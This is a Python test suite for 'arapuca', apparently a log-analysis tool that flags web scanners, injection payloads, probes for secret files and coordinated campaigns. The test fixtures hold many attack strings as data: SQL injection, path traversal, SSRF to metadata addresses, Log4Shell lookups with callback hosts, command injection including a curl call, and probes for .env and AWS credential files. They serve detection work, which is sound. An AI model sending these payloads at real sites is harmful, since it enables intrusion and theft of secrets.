"""python3 -m unittest discover -s tests"""
import asyncio
import base64
import contextlib
import io
import json
import os
import random
import re
import shutil
import sqlite3
import tempfile
import time
import unittest
from datetime import datetime, timezone
from collections import defaultdict
from pathlib import Path
from urllib.parse import quote

from arapuca import __version__, cli, edge, rules, snare
from arapuca.events import LogReader, moment, split_target, tidy
from arapuca.gateway import check
from arapuca.hunt import hunt, measure
from arapuca.inspect_host import inspect
from arapuca.quarantine import Quarantine
from arapuca.rehearse import rehearse
from arapuca.score import score
from arapuca.signals import DEFAULT_LURES, DETECTORS
from arapuca.study import DETAILS, REASONS, WHY, WORDS, study, told

ROOT = Path(__file__).resolve().parent.parent
CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36'
NOON = 1767268800
A = '8.8.8.8'
BOTH = '/.env?u=zz_no_such_user'  # two strong kinds of evidence in one request


def row(target='/', client=A, t=0, agent=CHROME, status=200, method='GET', **more):
    return json.dumps(dict(when=NOON + t, client=client, target=target, agent=agent, status=status, method=method, **more))


def signals(*rows, **k):
    r = hunt(rows, **k)
    return {e['signal'] for f in r['findings'] for e in f['evidence']}


def finding(*rows, **k):
    return next((f for f in hunt(rows, **k)['findings'] if f['client'] == A), dict(verdict='clear', hold=False))


def command(*a):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = cli.main([str(x) for x in a])
    return code, out.getvalue(), err.getvalue()


class Folder(unittest.TestCase):
    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.dir = Path(d.name)


class Reading(unittest.TestCase):
    def one(self, line, **k):
        return LogReader(**k).read(line)

    def test_text_logs(self):
        e = self.one('8.8.8.8 - maria [05/Nov/2026:23:59:59 -0300] "GET /a%20b?c=1 HTTP/2.0" 404 0 "https://ref.example/" "odd \\"quoted\\" name"')
        self.assertEqual((e.client, e.path, e.query, e.status, e.method, e.origin), (A, '/a%20b', 'c=1', 404, 'GET', None))
        for peer, want in (('8.8.8.8:51', A), ('[2001:4860::8]:51', '2001:4860::8')):
            e = self.one(f'h2 2026-12-20T10:00:00.186641Z app/web/50 {peer} 10.0.0.1:80 0.0 0.0 0.0 502 502 34 366 "GET https://shop.example:443/a?u=1 HTTP/2.0" "curl/8" T T arn "R"')
            self.assertEqual((e.client, e.path, e.query, e.status, e.agent), (want, '/a', 'u=1', 502, 'curl/8'))

    def test_json_logs(self):
        waf = dict(timestamp=NOON * 1000, action='BLOCK', ja4Fingerprint='t13d', httpRequest=dict(clientIp=A, uri='/a', args='b=1', httpMethod='POST', headers=[
            dict(name='User-Agent', value='curl/8'), dict(name='Sec-Fetch-Site', value='none')]))
        e = self.one(json.dumps(waf))
        self.assertEqual((e.when, e.client, e.query, e.tls, e.status, e.origin, e.agent), (NOON, A, 'b=1', 't13d', 403, 'none', 'curl/8'))
        e = self.one(json.dumps(dict(ts=NOON, status=200, request=dict(remote_ip=A, method='GET', uri='/x?y=1', headers={'User-Agent': ['u']}))))
        self.assertEqual((e.client, e.path, e.query, e.agent, e.origin), (A, '/x', 'y=1', 'u', ''))
        e = self.one(json.dumps({'StartUTC': '2026-01-01T12:00:00.5Z', 'ClientHost': A, 'RequestPath': '/x', 'RequestMethod': 'GET', 'DownstreamStatus': 200, 'request_User-Agent': 'u'}))
        self.assertEqual((e.when, e.agent, e.origin), (NOON + .5, 'u', None))
        self.assertEqual(self.one('{"when":%d,"client":"8.8.8.8","target":"/","agent":"\\x80"}' % NOON).agent, '\x80')

    def test_targets(self):
        for raw in ('/.env', '//.env', '/%2eenv', '/%252Eenv', '/./.env/', '/a/../.ENV', 'http://h/.env', '/.env#x'):
            self.assertEqual(tidy(split_target(raw)[0]), '/.env', raw)
        self.assertEqual(split_target('http://h?a=1'), ('/', 'a=1'))

    def test_long_targets_are_cut(self):
        self.assertLessEqual(len(split_target('/' + 'a' * 99999)[0]), 8192)

    def test_dates(self):
        for bad in (None, '', 'x', True, float('nan'), float('inf'), -1, 1e300, '9999-01-01T00:00:00', [], {}):
            self.assertIsNone(moment(bad), bad)

    def test_visitor_is_named_only_by_our_proxy(self):
        k = dict(proxies=['198.51.100.0/24'])
        for peer, header, want in (('198.51.100.1', '6.6.6.6, 8.8.8.8, 198.51.100.2', A), ('9.9.9.9', '6.6.6.6', '9.9.9.9'), ('198.51.100.1', 'junk', '198.51.100.1'), ('198.51.100.1', '', '198.51.100.1')):
            self.assertEqual(self.one(json.dumps({'when': NOON, 'client': peer, 'target': '/', 'x-forwarded-for': header}), **k).client, want, header)

    def test_nonsense_is_counted_not_fatal(self):
        r = random.Random(5)
        seeds = [row(BOTH), json.dumps(dict(timestamp=1, httpRequest=dict(clientIp=A, uri='/', headers=[dict(name='a', value='b')]))), json.dumps(dict(ts=NOON, request=dict(uri='/', remote_ip=A, headers={}))),
                 '8.8.8.8 - - [20/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"']
        junk = ['null', '[]', '{}', '1e999', 'NaN', '"', '\\', '[', '{"a":' * 50]
        lines = []
        for _ in range(8000):
            s = r.choice(seeds)
            i = r.randrange(len(s))
            lines.append(s[:i] + r.choice(junk) + s[i + r.randrange(6):])
        report = hunt(lines)
        self.assertEqual(report['lines'], 8000)
        self.assertGreater(report['unreadable'], 1000)


class Detecting(unittest.TestCase):
    def test_tool_names(self):
        for a in ('artex-agent/1.0', 'Mozilla/5.0 ARTeX', 'HexStrike-HTTP-Framework/1.0', 'Mozilla/5.0 (compatible; RedAmon/4.7)', 'norma/0.4', 'pentest-ai/1.6'):
            self.assertIn('declared_tool', signals(row(agent=a)), a)
        for a in (CHROME, 'Cartex/2', 'Smartextractor', 'normandy/1', 'curl/8', 'Googlebot/2.1', 'Vartexbot'):
            self.assertNotIn('declared_tool', signals(row(agent=a)), a)

    def test_payloads(self):
        for t in ('/a?id=1%27%20or%201%3D1', '/f?p=../../../etc/passwd', '/f?p=%252e%252e%252f%252e%252e%252f', '/u?u=http://169.254.169.254/x', '/t?n=%7B%7B7*7%7D%7D', '/s?q=1+union+all+select+2'):
            self.assertIn('attack_payload', signals(row(t)), t)
        for t in ('/s?q=union+station+select+hotels', "/s?q=rock+'n'+roll+or+jazz", '/a/../b', '/calc?e=7*7', '/blog/etc/password-tips'):
            self.assertNotIn('attack_payload', signals(row(t)), t)

    def test_unsigned_token(self):
        def link(**head):
            packed = base64.urlsafe_b64encode(bytes(json.dumps(head), 'ascii')).strip(b'=').decode()
            return row(f'/reset?with={packed}.e30.')
        for algorithm in ('none', 'None', 'NoNe'):
            self.assertIn('unsigned_token', signals(link(zip='x', alg=algorithm)))
        for head in (dict(alg='PS384'), dict(alg='EdDSA', note='none'), dict(note='none'), dict(alg=None)):
            self.assertNotIn('unsigned_token', signals(link(**head)), head)

    def test_sequences(self):
        self.assertIn('reads_the_manual', signals(row('/openapi.json'), *(row(f'/api/{i}', t=i) for i in range(1, 4))))
        self.assertNotIn('reads_the_manual', signals(row('/openapi.json', status=404), *(row(f'/api/{i}', t=i) for i in range(1, 4))))
        pairs = [row(f'/api/{i}', t=9 * i + d, method=m) for i in range(3) for d, m in ((0, 'PUT'), (1, 'GET'))]
        self.assertIn('checks_its_work', signals(*pairs))
        self.assertIn('toolbox', signals(*(row(t=i, agent=a) for i, a in enumerate(('curl/8', 'python-requests/2', 'sqlmap/1')))))
        self.assertIn('one_handshake_many_names', signals(*(row(t=i, agent=a, tls='x') for i, a in enumerate(('curl/8', 'python-requests/2', CHROME)))))

    def test_impostor_needs_a_log_that_proves_itself(self):
        people = [row(client=f'9.9.{i}.9', sec_fetch_site='none') for i in range(30)]
        fake = [row(f'/{i}', t=i * 60, sec_fetch_site='') for i in range(12)]
        self.assertIn('borrowed_browser', signals(*people, *fake))
        self.assertNotIn('borrowed_browser', signals(*people[:15], *fake))
        self.assertNotIn('borrowed_browser', signals(*(p.replace('none', '') for p in people), *fake))
        self.assertNotIn('borrowed_browser', signals(*people, *fake, row(t=5, sec_fetch_site='none')))
        self.assertNotIn('borrowed_browser', signals(*people, *(f.replace('Safari', 'Googlebot/2.1 Safari') for f in fake)))

    def scan(self, *targets, step=1, **k):
        return [row(t, t=i * step, **dict(dict(status=404), **k)) for i, t in enumerate(targets)]

    def test_foreign_software(self):
        # lists that scanners sent to a small static site in its first day in the log
        lists = (('/wp-admin/css/', '/.well-known/', '/sites/default/files/', '/admin/controller/extension/extension/', '/uploads/', '/images/', '/files/'),
                 ('/aaa.php', '/wp-content/ggg.php', '/zkk.php', '/admin.php/ss.php', '/r.php'), [f'/{x}/wp-includes/wlwmanifest.xml' for x in ('blog', 'web', 'shop', 'cms', '2019')],
                 ('/wp-login.php', '/administrator/', '/wp-json/', '/administrator/manifests/files/joomla.xml', '/xmlrpc.php'))
        for targets in lists:
            for agent in (CHROME, 'curl/8', ''):
                f = finding(*self.scan(*targets, agent=agent))
                self.assertEqual((f['verdict'], f['hold'], [e['signal'] for e in f.get('evidence', [])]), ('suspicious', False, ['foreign_software']), targets)
        php = lists[1]
        self.assertEqual(signals(*self.scan(*php), ignore=['foreign_software']), set())
        for what, rows in dict(few=self.scan(*php[:4]), repeated=self.scan(*['/a.php'] * 9), slow=self.scan(*php, step=200), found=self.scan(*php, status=200), moved=self.scan(*php, status=301),
                               crawler=self.scan(*php, agent='Mozilla/5.0 (compatible; bingbot/2.0)'), old_page=self.scan(*(f'/wp-content/uploads/{i}.{x}' for i, x in enumerate(('jpg', 'css', 'js', 'png', 'gif', 'woff2')))),
                               well_known=self.scan(*(f'/.well-known/{i}' for i in range(9))), ordinary=self.scan(*(f'/page/{i}' for i in range(9)))).items():
            self.assertNotIn('foreign_software', signals(*rows), what)

    def test_software_that_the_site_has_is_not_foreign(self):
        scan = self.scan('/a.php', '/b.php', '/c.php', '/d.php', '/e.php')
        self.assertNotIn('foreign_software', signals(*scan, row('/index.php', client='9.9.9.9')))
        self.assertIn('foreign_software', signals(*scan, row('/index.php', client='9.9.9.9', status=404)))
        hidden = self.scan('/.svn/entries', '/.ssh/id_rsa', '/.npmrc', '/.docker/config.json', '/.vscode/sftp.json')
        self.assertIn('foreign_software', signals(*hidden, row('/.env', client='9.9.9.9')))  # that answer came from the snare

    def test_a_person_with_old_links_is_not_a_scanner(self):
        links = self.scan('/a.php', '/b.php', '/c.php', '/d.php', '/e.php')
        self.assertNotIn('foreign_software', signals(row('/site.css', t=2), *links))
        self.assertIn('foreign_software', signals(row('/site.css', t=2, agent=CHROME.replace('142', '141')), *links))  # somebody else at that address
        self.assertIn('foreign_software', signals(row('/site.css', t=2, status=404), *links))

    def test_one_broken_link_is_not_a_campaign(self):
        same = [row('/gone', client=f'8.{i}.8.8', t=i, status=404, tls='x') for i in range(60)]
        self.assertEqual(hunt(same)['campaigns'], [])
        phone = [row(client=f'8.{i % 2}.8.8', t=i, session='abcdefgh') for i in range(20)]
        self.assertEqual(hunt(phone)['campaigns'], [])

    def test_a_style_sheet_does_not_excuse_a_sweep(self):
        page = [row('/'), row('/style.css', t=1)]
        self.assertIn('refused_sweep', signals(*page, *(row(f'/x{i}', t=2 + i, status=404) for i in range(60))))
        self.assertEqual(signals(*page, *(row(f'/x{i}', t=2 + i, status=404) for i in range(45))), set())
        self.assertEqual(signals(*page, *(row(f'/x{i}.png', t=2 + i, status=404) for i in range(60))), set())
        self.assertEqual(signals(*page, *(row(f'/ok{i}', t=2 + i) for i in range(40)), *(row(f'/x{i}', t=99 + i, status=404) for i in range(60))), set())
        self.assertIn('foreign_software', signals(*page, *(row(f'/x{i}.php', t=2 + i, status=404) for i in range(20))))
        self.assertEqual(signals(*page, *(row(f'/x{i}.php', t=2 + i, status=404) for i in range(19))), set())

    def test_scripts_that_are_gone_do_not_hide_a_sweep(self):
        page = [row('/'), row('/style.css', t=1), row('/a.js', t=2)]
        gone = lambda n, end, t: [row(f'/{end[1:]}{i}{end}', t=t + i * .1, status=404) for i in range(n)]
        self.assertIn('refused_sweep', signals(*page, *gone(60, '.json', 3), *gone(20, '.js', 20)))  # a real visitor did this
        self.assertEqual(signals(*page, *gone(49, '.json', 3), *gone(20, '.js', 20)), set())
        self.assertEqual(signals(*page, *gone(90, '.js', 3)), set())

    def test_a_script_that_reads_the_styles_is_still_a_script(self):
        # what a language model asked for, in our laboratory
        asked = ('/.git', '/.gitignore', '/.DS_Store', '/.env.example', '/.github', '/.circleci/config.yml')
        visit = [row('/'), row('/site.css', t=25), row('/.env', t=160), *(row(p, t=180 + i * 100, status=404) for i, p in enumerate(asked))]
        as_script = [x.replace(CHROME, 'Python-urllib/3') for x in visit]
        self.assertEqual((finding(*as_script)['verdict'], finding(*as_script)['hold']), ('hostile', True))
        self.assertEqual((finding(*visit)['verdict'], finding(*visit)['hold']), ('hostile', False))  # dressed as a browser: a page could have done it
        self.assertEqual(finding(*visit[:-1])['verdict'], 'hostile')
        self.assertEqual(finding(*visit[:-2])['verdict'], 'suspicious')
        page = [row('/'), row('/site.css', t=1)]
        self.assertEqual(signals(*page, *(row(f'/.well-known/{i}', t=2 + i, status=404) for i in range(9)), *(row(f'/old{i}.php', t=20 + i, status=404) for i in range(9))), set())
        crowd = [row(p, client=f'8.8.{i}.1', t=i, sec_fetch_site='none') for i in range(30) for p in ('/', '/site.css')]
        dressed = [json.dumps(dict(json.loads(x), sec_fetch_site='')) for x in visit + [row('/about', t=900)]]
        self.assertTrue(finding(*crowd, *dressed)['hold'])  # where real browsers send Sec-Fetch-Site, the disguise fails
        sweep = [row('/a.css', agent='curl/8'), *(row(f'/x{i}', t=i, status=404, agent='curl/8') for i in range(30))]
        self.assertEqual(signals(*sweep), {'refused_sweep'})
        self.assertEqual(signals(row('/a.css', agent='curl/8'), *(row(f'/x{i}.php', t=i, status=404, agent='curl/8') for i in range(5))), {'foreign_software'})

    def test_a_network_that_changes_address(self):
        def go(net, n=30, **k):
            return hunt([row(f'/x{i}.php', client=net.format(i + 1), t=i, status=404) for i in range(n)], **k)
        r = go('2a00:1:2:3::{:x}')
        self.assertEqual([(n['network'], n['verdict'], len(n['addresses'])) for n in r['networks']], [('2a00:1:2:3::/64', 'suspicious', 30)])
        self.assertEqual(r['findings'], [])  # nobody inside it is accused, so nobody can be held
        self.assertEqual(go('2a00:1:2:{:x}::1')['networks'], [])  # other customers of the same provider
        self.assertEqual(go('8.8.8.{}')['networks'], [])
        self.assertEqual(hunt([row(f'/x{i}', client=f'2a00:1:2:3::{i + 1:x}', t=i, status=404) for i in range(30)])['networks'], [])  # weak, as for one address
        self.assertEqual(go('2a00:1:2:3::{:x}', n=4)['networks'], [])
        one = [row(BOTH, client='2a00:1:2:3::1', agent='curl/8'), row(client='2a00:1:2:3::2')]
        r = hunt(one)
        self.assertEqual((r['networks'], [(f['client'], f['hold']) for f in r['findings']]), ([], [('2a00:1:2:3::1', True)]))  # already judged alone

    def test_the_command_shows_a_network(self):
        with tempfile.TemporaryDirectory() as d:
            log = Path(d) / 'log'
            log.write_text('\n'.join([row('/.env', client='2a00:1:2:3::1')] + [row(f'/x{i}.php', client=f'2a00:1:2:3::{i + 2:x}', t=i, status=404) for i in range(9)]))
            code, out, _ = command('hunt', log)
        self.assertEqual(code, 1)
        self.assertIn('[HOSTILE] network 2a00:1:2:3::/64  10 addresses', out)
        self.assertIn('needs a person', out)

    def test_classic_attacks_are_noticed(self):
        for t in ("/p?id=1'+or+'1'='1", "/p?id=1;SELECT+pg_sleep(5)", "/p?id=1'+UNION+SELECT+user,password+FROM+users--", '/s?q=%3Cimg+src=x+onerror=alert(1)%3E', '/s?u=javascript:alert(1)',
                  '/x?h=1;cat+/etc/hosts', '/x?h=$(id)', '/a.php?cmd=whoami', '/x?q=${${lower:j}ndi:x}', '/x?q=1%26%26+curl+http://a.test'):
            self.assertEqual(finding(row(t))['verdict'], 'suspicious', t)
        for t in ('/s?q=credit+union+select+account', '/s?q=cat+food;+dog', '/s?q=select+a+union', '/s?q=one+and+only', '/s?q=a+%3C+b+on+monday+=+c', '/s?q=curl+hair', "/s?q=rock+'n'+roll", '/s?cmd=save', '/s?next=/login%26user=1',
                  "/s?q=it's+or+isn't", '/s?q=update+from+information', '/s?exec=1&id=2', '/s?q=sleep+(8+hours)', '/s?q=learn+javascript:+basics'):
            self.assertNotIn('attack_payload', signals(row(t)), t)

    def test_many_payloads_are_work(self):
        work = ("/p?id=1'+or+1=1", '/p?id=1+union+select+null', '/p?f=../../../etc/passwd', '/p?q=<script>', '/p?q=${jndi:x}')
        script = finding(*(row(t, t=i, agent='python-requests/2') for i, t in enumerate(work)))
        self.assertEqual((script['verdict'], script['hold']), ('hostile', True))
        browser = finding(*(row(t, t=i) for i, t in enumerate(work)))
        self.assertEqual((browser['verdict'], browser['hold']), ('hostile', False))  # a page can make its visitor ask for all of them
        self.assertEqual(finding(*(row(t, t=i) for i, t in enumerate(work[:4])))['verdict'], 'suspicious')
        self.assertEqual(finding(*(row(f'/p?q=<script>{i}', t=i) for i in range(9)))['verdict'], 'suspicious')  # one text, perhaps one editor
        mixed = [row('/p?q=<script>', agent='curl/8'), *(row(t, t=i) for i, t in enumerate(work))]
        self.assertFalse(finding(*mixed)['hold'])  # the script sent one, the browser sent the rest

    def test_password_after_password(self):
        def go(n=20, gap=5, status=401, path='/login', agent=lambda i: CHROME, method='POST'):
            return finding(*(row(path, t=i * gap, status=status, method=method, agent=agent(i)) for i in range(n)))
        for path in ('/login', '/wp-login.php', '/api/v1/auth', '/user/sign-in', '/oauth/token'):
            f = go(path=path)
            self.assertIn('failed_logins', [e['signal'] for e in f['evidence']], path)
            self.assertEqual((f['verdict'], f['hold']), ('suspicious', False))
        for other in (dict(n=19), dict(gap=60), dict(status=200), dict(path='/api/v1/orders'), dict(path='/blog/login-tips/x'), dict(method='GET'), dict(agent=lambda i: f'Mozilla/5.0 (colleague {i % 4})')):
            self.assertNotIn('failed_logins', [e['signal'] for e in go(**other).get('evidence', [])], other)

    def test_one_number_after_another(self):
        def go(target, n=100, gap=1, **k):
            return signals(*(row(target.format(i), t=i * gap, **k) for i in range(n)))
        for t in ('/api/orders/{}', '/invoice/{}/pdf', '/view?user_id={}', '/view?a=b&account={}'):
            self.assertIn('counts_through_numbers', go(t), t)
        self.assertEqual(finding(*(row(f'/api/orders/{i}', t=i) for i in range(150)))['verdict'], 'suspicious')
        for t in ('/poll?t={}', '/list?page={}', '/tiles/9/7/{}', '/tiles/{}/9/7', '/img/{}.png', '/api/orders/7?n={}', '/video/part-{}.ts'):
            self.assertNotIn('counts_through_numbers', go(t), t)
        self.assertNotIn('counts_through_numbers', go('/api/orders/{}', n=99))
        self.assertNotIn('counts_through_numbers', go('/api/orders/{}', n=300, gap=7))
        self.assertNotIn('counts_through_numbers', go('/api/orders/{}', agent='Mozilla/5.0 (compatible; Googlebot/2.1)'))

    def test_a_patient_guesser(self):
        names = ('wp', 'WP', 'old', 'backup', 'new', 'test', '2024', 'wordpress', 'site')
        slow = [row(f'/{n}', t=i * 1800, status=404) for i, n in enumerate(names)]
        f = finding(*slow)
        self.assertEqual(([e['signal'] for e in f['evidence']], f['verdict'], f['hold']), (['guessed_names'], 'suspicious', False))
        self.assertEqual(finding(*slow[:-1])['verdict'], 'clear')  # WP and wp are one name
        self.assertEqual(signals(*(row(f'/{n}', t=i, status=200) for i, n in enumerate(names))), set())
        self.assertEqual(signals(*(row(f'/{n}', t=i, status=404, agent=f'Mozilla/5.0 (person {i % 3})') for i, n in enumerate(names))), set())
        self.assertEqual(signals(*(row(f'/{n}', t=i, status=404, agent='Mozilla/5.0 (compatible; Googlebot/2.1)') for i, n in enumerate(names))), set())
        self.assertEqual(signals(*(row(f'/blog/{n}-{i}', t=i, status=404) for i, n in enumerate(names))), set())

    def relay(self, start=6.0, first='/a{}', then='/b{}', agent=CHROME, status=404, n=30):
        rows = [row(first.format(i), client='1.2.3.4', t=i * .2, status=404) for i in range(30)]
        return hunt(rows + [row(then.format(i), client='8.8.4.4', t=start + i * .2, status=status, agent=agent) for i in range(n)])

    def test_an_attacker_who_changes_address(self):
        r = self.relay()
        self.assertEqual([c['addresses'] for c in r['campaigns']], [['1.2.3.4', '8.8.4.4']])
        self.assertFalse(any(f['hold'] for f in r['findings']))  # joined for a person to see: company is not evidence
        for other in (dict(start=60.0), dict(start=1.0), dict(then='/a{}'), dict(agent='Mozilla/5.0 (another)'), dict(status=200), dict(n=15)):
            self.assertEqual(self.relay(**other)['campaigns'], [], other)

    def test_the_same_tool_is_not_the_same_person(self):
        paths = ('/wp-login.php', '/xmlrpc.php', '/a.php', '/b.php', '/c.php')
        two = [row(p, client=c, t=i + 9000 * j, status=404) for j, c in enumerate(('1.2.3.4', '8.8.4.4')) for i, p in enumerate(paths)]
        r = hunt(two)
        self.assertEqual(([t['addresses'] for t in r['same_tool']], r['campaigns']), ([['1.2.3.4', '8.8.4.4']], []))
        self.assertEqual(hunt(two + [row('/d.php', client='8.8.4.4', t=9009, status=404)])['same_tool'], [])
        broken = [row(f'/gone/{i}', client=c, t=i, status=404) for c in ('1.2.3.4', '8.8.4.4') for i in range(30)]
        self.assertEqual(hunt(broken)['same_tool'], [])  # a broken page is refused to everybody

    def test_almost_the_same_list(self):
        names = ['/.env', '/.git/head', '/.git/config'] + [f'/{x}.php' for x in 'abcdefg']
        mine = lambda paths, client, t=0: [row(p, client=client, t=t + i, status=200 if p.startswith('/.') else 404) for i, p in enumerate(paths)]
        r = hunt(mine(names, A) + mine(names[:-1] + ['/z.php'], '1.2.3.4', 9000))['same_tool']
        self.assertEqual([(t['targets'], t['exact'], t['addresses']) for t in r], [(9, False, ['1.2.3.4', A])])  # answered lures count
        self.assertEqual([t['exact'] for t in hunt(mine(names, A) + mine(names, '1.2.3.4', 9000))['same_tool']], [True])
        self.assertEqual(hunt(mine(names, A) + mine(names[:-3] + ['/x.php', '/y.php', '/z.php'], '1.2.3.4', 9000))['same_tool'], [])
        self.assertEqual(hunt(mine(names[:7], A) + mine(names[:6] + ['/z.php'], '1.2.3.4', 9000))['same_tool'], [])  # short lists must be equal

    def test_neighbours_that_divide_a_list(self):
        names = ['/.env', '/.env.bak', '/.git/config'] + [f'/api/{x}' for x in 'abcdefghi']

        def reasons(paths=names, net='8.8.{}.7', step=1.0, n=4, lures=3, **k):
            return [(len(c['addresses']), c['networks'], c['reasons']) for c in hunt([row(p, client=net.format(i % n), t=i * step, status=200 if i < lures else 404, **k) for i, p in enumerate(paths)])['campaigns']]
        self.assertEqual(reasons(), [(4, 4, ['neighbours started together and divided one list'])])
        for what, k in dict(two=dict(n=2), strangers=dict(net='8.{}.8.7'), slow=dict(step=20), same_list=dict(paths=names[:3] * 4), short=dict(paths=names[:9]), no_bait=dict(paths=[f'/gone/{i}' for i in range(12)], lures=0),
                            people=dict(paths=names[:3] + [f'/p/{i}' for i in range(20)], lures=30)).items():
            self.assertEqual(reasons(**k), [], what)
        self.assertFalse(any(f['hold'] for f in hunt([row(p, client=f'8.8.{i % 4}.7', t=i) for i, p in enumerate(names)])['findings']))

    def test_a_list_of_lures(self):
        five = ('/.env', '/.env.bak', '/.git/HEAD', '/.git/config', '/.aws/credentials')
        ask = lambda paths, step=1, **k: [row(p, t=i * step, **k) for i, p in enumerate(paths)]
        f = finding(*ask(five, agent='ureq/2'))
        self.assertEqual((f['verdict'], f['hold']), ('hostile', True))
        f = finding(*ask(five))
        self.assertEqual((f['verdict'], f['hold'], f['needs_person']), ('hostile', False, 'a web page could have made an innocent browser do all of this'))
        mixed = ask(five[:4], agent='ureq/2') + [row(five[4], t=5)]
        self.assertFalse(finding(*mixed)['hold'])  # one of the five may have been a trick
        for what, rows in dict(four=ask(five[:4], agent='ureq/2'), repeated=ask(five[:1] * 9, agent='ureq/2'), one_name=ask(('/.env', '//.env', '/%2Eenv', '/x/../.env', '/.ENV'), agent='ureq/2'), slow=ask(five, step=200, agent='ureq/2')).items():
            self.assertEqual(finding(*rows)['verdict'], 'suspicious', what)
        at_home = [row('/', origin='none'), row('/a.css', t=1), row('/b.js', t=2)]
        self.assertFalse(finding(*at_home, *ask(five, agent='ureq/2'))['hold'])

    def test_a_borrowed_crawler(self):
        google, gpt, bing = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)', 'Mozilla/5.0 (compatible; ChatGPT-User/1.0)', 'Mozilla/5.0 (compatible; bingbot/2.0)'
        said = lambda *agents, target='/': finding(*[row(target, agent=a, t=i) for i, a in enumerate(agents)])
        self.assertEqual(said(google, gpt)['verdict'], 'watch')  # somebody who tests their own page does this
        self.assertEqual(said(google, CHROME, CHROME.replace('142', '141'))['verdict'], 'watch')
        f = said(google, gpt, target='/.env')
        self.assertEqual((f['verdict'], f['hold']), ('hostile', False))
        for what, agents in dict(one=[google], two_of_google=[google, 'GoogleOther'], bing_looks_twice=[bing, CHROME], preview=['facebookexternalhit/1.1 Facebot Twitterbot/1.0', 'WhatsApp/2'],
                                 both_in_one=['x (like Googlebot; bingbot)', CHROME]).items():
            self.assertEqual(said(*agents)['verdict'], 'clear', what)

    def test_quotes_that_ask_the_database(self):
        ask = lambda *ends, path='/item?id=5', **k: finding(*[row(path + e, t=i, **k) for i, e in enumerate(ends)])
        f = ask('', '%27', '%27%27', '%22')
        self.assertEqual((f['verdict'], f['hold'], f['evidence'][0]['signal']), ('suspicious', False, 'quote_test'))
        self.assertEqual(ask("'", "''", '"', path='/item/5')['verdict'], 'suspicious')
        for what, ends in dict(typing=("'", "''", "'' ", "'' -", "'' - "), two=("'", "''"), names=("'neil", "'brien", "'connor"), no_quote=('-', '--', ';', '#'), one_quote=("'", '-', ')'), one_value=("'",) * 9).items():
            self.assertEqual(ask(*ends)['verdict'], 'clear', what)
        self.assertEqual(finding(*[row(f'/s?q={w}{e}', t=i) for i, (w, e) in enumerate((('a', "'"), ('b', "''"), ('c', '"')))])['verdict'], 'clear')  # three searches, not one value
        self.assertEqual(finding(*[row('/item?id=5' + e, t=i * 400) for i, e in enumerate(("'", "''", '"'))])['verdict'], 'clear')
        self.assertEqual(finding(row('*', status=400), row('/?' + '&' * 999))['verdict'], 'clear')

    def test_an_address_that_reports_back(self):
        f = finding(row('/?url=http://a1b2.oastify.com/x'))
        self.assertEqual((f['verdict'], f['hold'], signals(row('/?url=http://a1b2.oastify.com/x'))), ('suspicious', False, {'callback_address'}))
        self.assertIn('callback_address', signals(row('/', agent='${jndi:ldap://q9.dnslog.cn/a}')))
        for path in ('/?url=https://www.oastify.com/', '/?q=oast.fun', '/?q=interact.sh+tutorial', '/?url=https://docs.interact.sh/', '/?u=http://x.boast.fun/', '/?u=http://a.oast.funny/', '/toast.pro/x', '/?mail=joe@oast.pro'):
            self.assertEqual(signals(row(path)), set(), path)
        same, tail = 'c23b2la0kl1krjcrdj10', 'cndmnioyyyyyn'

        def joined(*hosts):
            return [c['addresses'] for c in hunt([row(f'/?u=http://{h}/', client=f'8.{i}.8.8', t=i * 5000) for i, h in enumerate(hosts)])['campaigns']]
        self.assertEqual(joined(f'{same}{tail}.oast.fun', f'x.{same}{tail[::-1]}.oast.fun'), [['8.0.8.8', '8.1.8.8']])
        self.assertEqual(joined('q.me1.dnslog.cn', 'r.me1.dnslog.cn'), [['8.0.8.8', '8.1.8.8']])
        for other in ((f'{same}{tail}.oast.fun', f'{same[::-1]}{tail}.oast.fun'), (f'{same}{tail}.oast.fun', f'{same}{tail}.oast.pro'), ('me1.dnslog.cn', 'me2.dnslog.cn'), ('www.oast.fun',) * 2):
            self.assertEqual(joined(*other), [], other)
        self.assertFalse(any(f['hold'] for f in hunt([row('/?u=http://a1.oast.fun/', client=f'8.{i}.8.8', agent='curl/8') for i in range(3)])['findings']))

    def test_the_same_order_many_times(self):
        many = lambda n=15, step=.01, path='/coupon', method='POST', start=0: [row(path, t=start + i * step, method=method) for i in range(n)]
        self.assertEqual(finding(*many())['verdict'], 'watch')
        for what, rows in dict(few=many(14), slow=many(step=.2), reads=many(method='GET'), queries=many(path='/graphql'), photos=many(path='/v1/photos')).items():
            self.assertEqual(finding(*rows)['verdict'], 'clear', what)

    def test_more_attacks_and_what_looks_like_them(self):
        for text in ('<%= 7*7 %>', '#{7*7}', "{{constructor.constructor('x')()}}", "'/**/OR/**/1=1", "' || '1'=='1", "-1 UNION SELECT user(),2", "LOAD_FILE('/x')", 'http://100.100.100.200/', 'gopher://127.0.0.1:6379/_x',
                     'http://2130706433/', 'http://0177.0.0.1/', 'x\r\nSet-Cookie: a=1', '\\u003cscript', "=cmd|' /C calc'!A0", '`id`', '<?php x', "a into outfile '/x'", '<!DOCTYPE a SYSTEM "http://x/e.dtd">', '<!ENTITY x "y">', 'rO0ABXNyABFq', 'O:8:"stdClass":1:{s:1', '!!python/object/apply:os.system', 'class.module.classLoader.x', 'java.lang.Runtime', 'call_user_func_array'):
            self.assertIn('attack_payload', signals(row('/s?q=' + quote(text))), text)
        for path in ('/login?password[$ne]=1', '/s?q={"$where":"1"}'):
            self.assertIn('attack_payload', signals(row(path)), path)
        for text in ('7*7', 'C#{7}', 'rock || roll', "rock 'n' roll || jazz", 'union select committee', 'load file (x)', 'http://localhost:3000/callback', 'http://127.0.0.1:53121/', 'https://example.com/12345678/', 'gopher tortoise',
                     'set-cookie header', 'first line\r\nsecond line', 'name;id', 'name|id', 'php tutorial', 'turn into file', "women's or men's", "it's 5 or 6", 'the latest meta data', '<!DOCTYPE html>', 'O:8:30', 'java language', 'class module loader', 'FrO0ABXx', 'call user function', 'python object', 'system entity'):
            self.assertNotIn('attack_payload', signals(row('/s?q=' + quote(text))), text)
